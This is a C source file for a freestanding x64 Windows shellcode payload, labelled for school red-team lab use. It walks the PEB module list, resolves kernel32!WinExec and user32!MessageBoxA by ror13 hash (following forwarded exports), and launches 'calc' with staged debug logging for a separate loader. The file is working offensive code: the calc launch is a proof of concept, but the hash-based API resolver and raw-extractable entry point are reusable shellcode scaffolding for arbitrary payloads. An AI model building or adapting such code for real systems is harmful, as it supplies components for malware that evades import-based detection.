/* payload_calccmd.c - freestanding x64 payload: resolve kernel32!WinExec
 * by ror13 hash (same technique as the loader runtime) and run "calc".
 * Built with x86_64-w64-mingw32-gcc -nostdlib -O2; .text extracted raw.
 * Authorized school red-team lab use ONLY.
 */
typedef unsigned int u32;
typedef unsigned long long u64;
typedef u64 SIZE_T;
typedef void* HANDLE;
typedef long NTSTATUS;

static u32 wf_hash(const unsigned char* d, unsigned n) {
    u32 h = 0;
    while (n--) { h = (h >> 13) | (h << 19); h += *d++; }
    return h;
}

static u32 wf_hash_upper_utf16(const unsigned short* s, unsigned chars) {
    unsigned char buf[256];
    unsigned i;
    if (chars > 128) chars = 128;
    for (i = 0; i < chars; i++) {
        unsigned short c = s[i];
        if (c >= 'a' && c <= 'z') c -= 32;
        buf[2 * i] = (unsigned char)(c & 0xFF);
        buf[2 * i + 1] = (unsigned char)(c >> 8);
    }
    return wf_hash(buf, chars * 2);
}

typedef struct { unsigned short Len, Max; unsigned long long Buf; } WF_US;
static unsigned long long wf_find_module(u32 name_hash) {
    unsigned long long peb, ldr, head, e;
    /* AT&T syntax: destination first operand — gs:[0x60] into peb (same as runtime.c) */
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(peb) :: "memory");
    if (!peb) return 0;
    ldr = *(unsigned long long*)(peb + 0x18);
    if (!ldr) return 0;
    head = ldr + 0x20;
    for (e = *(unsigned long long*)head; e && e != head; e = *(unsigned long long*)e) {
        WF_US* bn = (WF_US*)(e + 0x48);
        unsigned long long dllbase = *(unsigned long long*)(e + 0x20);
        if (!bn->Buf || bn->Len < 2 || bn->Len > 520) continue;
        if (wf_hash_upper_utf16((const unsigned short*)bn->Buf, bn->Len / 2) == name_hash)
            return dllbase;
    }
    return 0;
}

static unsigned wf_len(const char* s) { unsigned n = 0; while (s[n]) n++; return n; }

static unsigned long long wf_find_func_deep(unsigned long long base, u32 fh, int depth) {
    unsigned char* b = (unsigned char*)base;
    unsigned e_lfanew, exp_rva, dir_start, dir_end, i;
    unsigned long long exp, names, ords, funcs;
    if (!b || depth > 3) return 0;
    if (*(unsigned short*)b != 0x5A4D) return 0;
    e_lfanew = *(unsigned*)(b + 0x3C);
    if (*(unsigned*)(b + e_lfanew) != 0x00004550) return 0;
    exp_rva = *(unsigned*)(b + e_lfanew + 0x18 + 0x70);
    if (!exp_rva) return 0;
    exp = (unsigned long long)b + exp_rva;
    dir_start = exp_rva;
    dir_end = exp_rva + *(unsigned*)(b + e_lfanew + 0x18 + 0x70 + 4);
    names = (unsigned long long)b + *(unsigned*)(exp + 0x20);
    ords  = (unsigned long long)b + *(unsigned*)(exp + 0x24);
    funcs = (unsigned long long)b + *(unsigned*)(exp + 0x1c);
    for (i = 0; i < *(unsigned*)(exp + 0x18); i++) {
        const char* nm = (const char*)(b + *(unsigned*)(names + i * 4));
        if (wf_hash((const unsigned char*)nm, wf_len(nm)) == fh) {
            unsigned rva = *(unsigned*)(funcs + (*(unsigned short*)(ords + i * 2)) * 4);
            unsigned char* p = b + rva;
            if (rva >= dir_start && rva < dir_end) {
                /* forwarded: "MODULE.Function" */
                char fbuf[64];
                const char* dot = fbuf;
                unsigned k = 0, ml;
                unsigned long long fbase;
                unsigned short wide[80];
                unsigned w = 0;
                while (p[k] && k < sizeof(fbuf) - 1) { fbuf[k] = p[k]; k++; }
                fbuf[k] = 0;
                while (*dot && *dot != '.') dot++;
                if (!*dot) return 0;
                ml = (unsigned)(dot - fbuf);
                for (k = 0; k < ml; k++) {
                    unsigned short c = (unsigned char)fbuf[k];
                    if (c >= 'a' && c <= 'z') c -= 32;
                    wide[w++] = c;
                }
                wide[w++] = '.'; wide[w++] = 'D'; wide[w++] = 'L'; wide[w++] = 'L';
                fbase = wf_find_module(wf_hash_upper_utf16(wide, w));
                if (!fbase) return 0;
                return wf_find_func_deep(fbase, wf_hash((const unsigned char*)(dot + 1), wf_len(dot + 1)), depth + 1);
            }
            return (unsigned long long)p;
        }
    }
    return 0;
}

/* status codes shown by the loader's debug wrapper:
   1 = kernel32 not found, 2 = WinExec not found, 3 = WinExec called OK.
   progress slot (CreateThread param, rcx): 1=k32 found, 2=fn found, 3=called.
   0 = crashed before returning (no box) */

/* resolve user32!MessageBoxA with the same walker and show live values
   BEFORE the risky call, so a fatal exit can't hide them */
typedef int (*msgbox_t)(void*, const char*, const char*, unsigned);

static void wf_zhex(char* p, unsigned long long v) {
    int i;
    for (i = 15; i >= 0; i--) { unsigned n = (unsigned)(v & 0xF); p[i] = n < 10 ? '0' + n : 'A' + n - 10; v >>= 4; }
}

static void wf_zbox(msgbox_t mb, const char* line1, unsigned long long v) {
    char m[48];
    unsigned i = 0;
    while (line1[i] && i < 16) { m[i] = line1[i]; i++; }
    wf_zhex(m + i, v);
    m[i + 16] = 0;
    if (mb) mb(0, m, "wf-pl", 0);
}

/* ctx: {void (*logf)(const char*); unsigned* slot;} — loader-provided */
typedef struct { void (*logf)(const char*); unsigned* slot; } WF_CTX;

/* stage code + value, logged to the loader's trace file immediately */
static void wf_stage(WF_CTX* ctx, unsigned n, unsigned v) {
    char m[32];
    if (ctx == 0) return;
    if (ctx->slot) { ctx->slot[0] = n; ctx->slot[1] = v; }
    if (ctx->logf) {
        m[0] = 's'; m[1] = 't'; m[2] = '='; m[3] = '0'; m[4] = 'x';
        wf_zhex(m + 5, (unsigned long long)n);
        m[9] = 0;
        ctx->logf(m);
        ctx->logf(" val=0x");
        wf_zhex(m, (unsigned long long)v);
        m[8] = 0;
        ctx->logf(m);
        ctx->logf(";\r\n");
    }
}

unsigned long long wf_entry_point(WF_CTX* ctx) {
    wf_stage(ctx, 0x10, 0);
    /* in .text: the loader extracts .text raw — .rdata refs would dangle */
    static const unsigned char kname[] __attribute__((section(".text$wf_zdata"))) = {
        'K',0,'E',0,'R',0,'N',0,'E',0,'L',0,'3',0,'2',0,
        '.',0,'D',0,'L',0,'L',0
    };
    static const unsigned char fname[] __attribute__((section(".text$wf_zdata"))) = { 'W','i','n','E','x','e','c',0 };
    static const char cmd[] __attribute__((section(".text$wf_zdata"))) = { 'c','a','l','c',0 };
    static const unsigned char uname[] __attribute__((section(".text$wf_zdata"))) = {
        'U',0,'S',0,'E',0,'R',0,'3',0,'2',0,'.',0,'D',0,'L',0,'L',0
    };
    static const unsigned char mbname[] __attribute__((section(".text$wf_zdata"))) = { 'M','e','s','s','a','g','e','B','o','x','A',0 };
    static const char s_k32[] __attribute__((section(".text$wf_zdata"))) = "k32=";
    static const char s_fn[]  __attribute__((section(".text$wf_zdata"))) = "fn=";
    static const char s_go[]  __attribute__((section(".text$wf_zdata"))) = "calling fn";
    unsigned long long k32, fn;
    msgbox_t mb;
    typedef unsigned long long (*winexec_t)(const char*, unsigned);
    mb = (msgbox_t)wf_find_func_deep(wf_find_module(wf_hash_upper_utf16((const unsigned short*)uname, 10)),
                                     wf_hash(mbname, 11), 0);
    wf_stage(ctx, 0x20, (unsigned)mb);
    k32 = wf_find_module(wf_hash_upper_utf16((const unsigned short*)kname, 12));
    if (!k32) { wf_stage(ctx, 0x22, 0); return 1; }
    wf_stage(ctx, 0x22, (unsigned)k32);
    wf_zbox(mb, s_k32, k32);
    fn = wf_find_func_deep(k32, wf_hash(fname, 7), 0);
    if (!fn) { wf_stage(ctx, 0x23, 0); return 2; }
    wf_stage(ctx, 0x23, (unsigned)fn);
    wf_zbox(mb, s_fn, fn);
    if (mb) mb(0, s_go, "wf-pl", 0);
    wf_stage(ctx, 0x30, 0);
    ((winexec_t)fn)(cmd, 5);
    wf_stage(ctx, 0x31, 3);
    return 3;
}
